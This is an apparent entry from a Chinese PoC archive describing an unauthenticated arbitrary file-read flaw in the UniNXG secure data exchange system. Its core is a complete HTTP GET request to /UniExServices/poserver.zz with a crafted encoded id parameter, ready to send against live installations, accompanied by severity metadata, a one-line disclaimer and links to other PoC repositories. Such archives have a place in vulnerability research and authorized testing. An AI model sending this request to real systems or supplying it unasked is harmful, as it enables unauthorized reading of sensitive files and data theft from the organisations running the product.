---
title: 联软安渡UniNXG安全数据交换系统 /UniExServices/poserver.zz 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,两高一弱2025
vendor: ''
product: 联软安渡UniNXG
published: '2025-07-10'
poc: Public
language: http
source: https://gobysec.net/updates#UniNXG
biupoc_url: https://poc.biu.life/ti/Q1d-87gmx6nvw6zni-1M17OB0koMr_uvrIAOCWkIT1zL1h1FBCAK1zaKJ_cwXLWTcBsZDZ-QlXFG-am8xwxU6uHCBMpXAhqMiXkX0mlRUDrIBXLqjfsoJv4WnxXbhkU7KSDJt_eV8Ys83PCk1gDTMSc
references:
- https://github.com/AboSteam/POPC/blob/main/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/l1593572468/article/details/138914709
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://www.ddpoc.com/DVB-2023-5613.html
- https://cn-sec.com/archives/2741782.html
- https://blog.csdn.net/weixin_28607671/article/details/158172047
- https://gitee.com/jacksongreen/POC/blob/main/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# 联软安渡UniNXG安全数据交换系统 /UniExServices/poserver.zz 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q1d-87gmx6nvw6zni-1M17OB0koMr_uvrIAOCWkIT1zL1h1FBCAK1zaKJ_cwXLWTcBsZDZ-QlXFG-am8xwxU6uHCBMpXAhqMiXkX0mlRUDrIBXLqjfsoJv4WnxXbhkU7KSDJt_eV8Ys83PCk1gDTMSc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,两高一弱2025
- **影响产品**：联软安渡UniNXG
- **收录日期**：2025-07-10
- **PoC 状态**：Public

## 描述

联软安渡UniNXG安全数据交换系统存在任意文件读取漏洞，攻击者可以通过构造加密的恶意请求，未经身份验证读取系统内部敏感文件，可能导致敏感信息泄露。

## PoC

```http
GET /UniExServices/poserver.zz?pgop=opendiskdoc&id=KmcgY3MtK3IpLSRfOXE9YmpkL2orbBdrKztnJCltInIrbDhyP24rOzhjPHI= HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip
Cache-Control: max-age=0
Connection: keep-alive
Sec-Ch-Ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2025/2025_联软安渡uninxg安全数据交换系统-uniexservices-poserver-zz-文件读取漏洞.http`](../../pocs/2025/2025_联软安渡uninxg安全数据交换系统-uniexservices-poserver-zz-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#UniNXG
- https://github.com/AboSteam/POPC/blob/main/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/l1593572468/article/details/138914709
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://www.ddpoc.com/DVB-2023-5613.html
- https://cn-sec.com/archives/2741782.html
- https://blog.csdn.net/weixin_28607671/article/details/158172047
- https://gitee.com/jacksongreen/POC/blob/main/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
